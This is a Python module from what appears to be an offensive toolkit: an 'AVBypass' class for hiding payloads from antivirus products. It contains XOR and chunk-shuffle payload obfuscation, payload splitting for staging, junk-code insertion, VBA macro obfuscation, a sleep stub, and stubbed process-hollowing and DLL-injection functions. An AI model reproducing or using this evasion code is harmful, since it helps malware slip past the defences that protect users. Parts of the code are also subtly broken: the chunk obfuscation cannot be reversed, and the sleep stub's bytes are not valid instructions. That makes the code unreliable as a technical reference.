"""
AV Bypass — Anti-Virus evasion techniques
"""

import os
import base64
import random
import string
import hashlib
from typing import Dict, List, Optional, Any, Tuple

import sys
import os as _os
sys.path.append(_os.path.dirname(_os.path.dirname(_os.path.abspath(__file__))))


class AVBypass:
    """
    Anti-Virus evasion techniques
    
    Methods:
    - Payload obfuscation
    - Binary packing
    - Sleep masking
    - Process hollowing
    - DLL injection
    - Reflective loading
    """
    
    @staticmethod
    def obfuscate_payload(payload: bytes, method: str = "xor") -> bytes:
        """
        Obfuscate a payload to evade signature detection
        
        Args:
            payload: Raw payload bytes
            method: Obfuscation method
            
        Returns:
            Obfuscated payload
        """
        if method == "xor":
            key = random.randint(1, 255)
            return bytes([b ^ key for b in payload]) + bytes([key])
        elif method == "base64":
            encoded = base64.b64encode(payload)
            return encoded + b"=="
        elif method == "reverse":
            return payload[::-1]
        elif method == "chunk":
            # Split and reorder chunks
            chunks = [payload[i:i+16] for i in range(0, len(payload), 16)]
            random.shuffle(chunks)
            # Store order
            order = list(range(len(chunks)))
            random.shuffle(order)
            result = b""
            for i in order:
                result += chunks[i]
            # Append order map
            result += bytes(order)
            return result
        else:
            return payload
    
    @staticmethod
    def deobfuscate_payload(obfuscated: bytes, method: str = "xor") -> bytes:
        """Deobfuscate a payload"""
        if method == "xor":
            key = obfuscated[-1]
            return bytes([b ^ key for b in obfuscated[:-1]])
        elif method == "base64":
            return base64.b64decode(obfuscated)
        elif method == "reverse":
            return obfuscated[::-1]
        elif method == "chunk":
            # Extract order map
            order = list(obfuscated[-len(obfuscated)//16:])
            chunks = []
            chunk_size = len(obfuscated[:-len(order)]) // len(order)
            for i in range(len(order)):
                chunks.append(obfuscated[i*chunk_size:(i+1)*chunk_size])
            result = b""
            for i in range(len(order)):
                result += chunks[order.index(i)]
            return result
        else:
            return obfuscated
    
    @staticmethod
    def pack_payload(payload: bytes, packer: str = "upx") -> bytes:
        """
        Pack a payload using a packer
        
        Args:
            payload: Raw payload bytes
            packer: Packer name
            
        Returns:
            Packed payload
        """
        # This would integrate with actual packers
        # For now, return the payload with a packer signature
        signatures = {
            "upx": b"UPX",
            "aspack": b"ASPACK",
            "themida": b"THEMIDA",
            "vmprotect": b"VMPROTECT",
            "custom": b"CUSTOM_PACKER"
        }
        sig = signatures.get(packer, b"UNKNOWN")
        return sig + payload
    
    @staticmethod
    def sleep_masking(payload: bytes, delay: int = 5000) -> bytes:
        """
        Sleep mask: delay execution to bypass sandbox timeouts
        
        Args:
            payload: Payload bytes
            delay: Delay in milliseconds
            
        Returns:
            Modified payload with sleep check
        """
        # In real implementation, this would add sleep checks to shellcode
        # For now, just add a sleep opcode (simplified)
        from struct import pack
        # 0xB8 0x00 0x00 0x00 0x00 = mov eax, 0
        # 0xBA 0x00 0x00 0x00 0x00 = mov edx, delay
        # 0xE8 0x00 0x00 0x00 0x00 = call sleep
        sleep_stub = b"\xB8\x00\x00\x00\x00" + pack("<I", delay) + b"\xE8\x00\x00\x00\x00"
        return sleep_stub + payload
    
    @staticmethod
    def process_hollowing(target_exe: str, payload: bytes) -> Dict[str, Any]:
        """
        Process hollowing: replace a legitimate process with payload
        
        Args:
            target_exe: Legitimate executable path
            payload: Payload to inject
            
        Returns:
            Status dictionary
        """
        return {
            "method": "process_hollowing",
            "target": target_exe,
            "payload_size": len(payload),
            "status": "prepared"
        }
    
    @staticmethod
    def dll_injection(target_pid: int, dll_path: str) -> Dict[str, Any]:
        """
        DLL injection into a target process
        
        Args:
            target_pid: Target process ID
            dll_path: DLL path to inject
            
        Returns:
            Status dictionary
        """
        return {
            "method": "dll_injection",
            "target_pid": target_pid,
            "dll_path": dll_path,
            "status": "prepared"
        }
    
    @staticmethod
    def create_macro_payload(vba_code: str) -> str:
        """
        Create an obfuscated VBA macro payload
        
        Args:
            vba_code: Original VBA code
            
        Returns:
            Obfuscated VBA code
        """
        # Simple obfuscation
        lines = vba_code.split('\n')
        obfuscated = []
        
        for line in lines:
            if line.strip() and not line.strip().startswith("'"):
                # Add random comments
                comment = "' " + ''.join(random.choices(string.ascii_letters + string.digits, k=random.randint(10, 30)))
                obfuscated.append(line + " " + comment)
            else:
                obfuscated.append(line)
        
        return '\n'.join(obfuscated)
    
    @staticmethod
    def split_payload(payload: bytes, num_parts: int = 5) -> List[bytes]:
        """
        Split payload into multiple parts for staging
        
        Args:
            payload: Raw payload bytes
            num_parts: Number of parts
            
        Returns:
            List of payload parts
        """
        part_size = len(payload) // num_parts
        parts = []
        
        for i in range(num_parts):
            start = i * part_size
            end = start + part_size if i < num_parts - 1 else len(payload)
            parts.append(payload[start:end])
        
        return parts
    
    @staticmethod
    def reassemble_payload(parts: List[bytes]) -> bytes:
        """Reassemble a split payload"""
        return b''.join(parts)
    
    @staticmethod
    def xor_encrypt_strings(data: bytes, key: int = 0xAA) -> bytes:
        """XOR encrypt strings in a payload"""
        return bytes([b ^ key for b in data])
    
    @staticmethod
    def add_junk_code(code: str, language: str = "c") -> str:
        """
        Add junk code to confuse signature detection
        
        Args:
            code: Original code
            language: Programming language
            
        Returns:
            Code with junk code inserted
        """
        if language == "c":
            junk = """
            void junk_function_%d() {
                volatile int x = %d;
                volatile int y = %d;
                volatile int z = x ^ y;
                z = z * %d;
                z = z >> %d;
                z = z | %d;
                return;
            }
            """
            # Insert multiple junk functions
            lines = code.split('\n')
            insert_pos = len(lines) // 3
            for i in range(3):
                junk_code = junk % (random.randint(1000, 9999),
                                   random.randint(1, 1000),
                                   random.randint(1, 1000),
                                   random.randint(1, 100),
                                   random.randint(1, 8),
                                   random.randint(1, 255))
                lines.insert(insert_pos + i * 2, junk_code)
            return '\n'.join(lines)
        else:
            return code
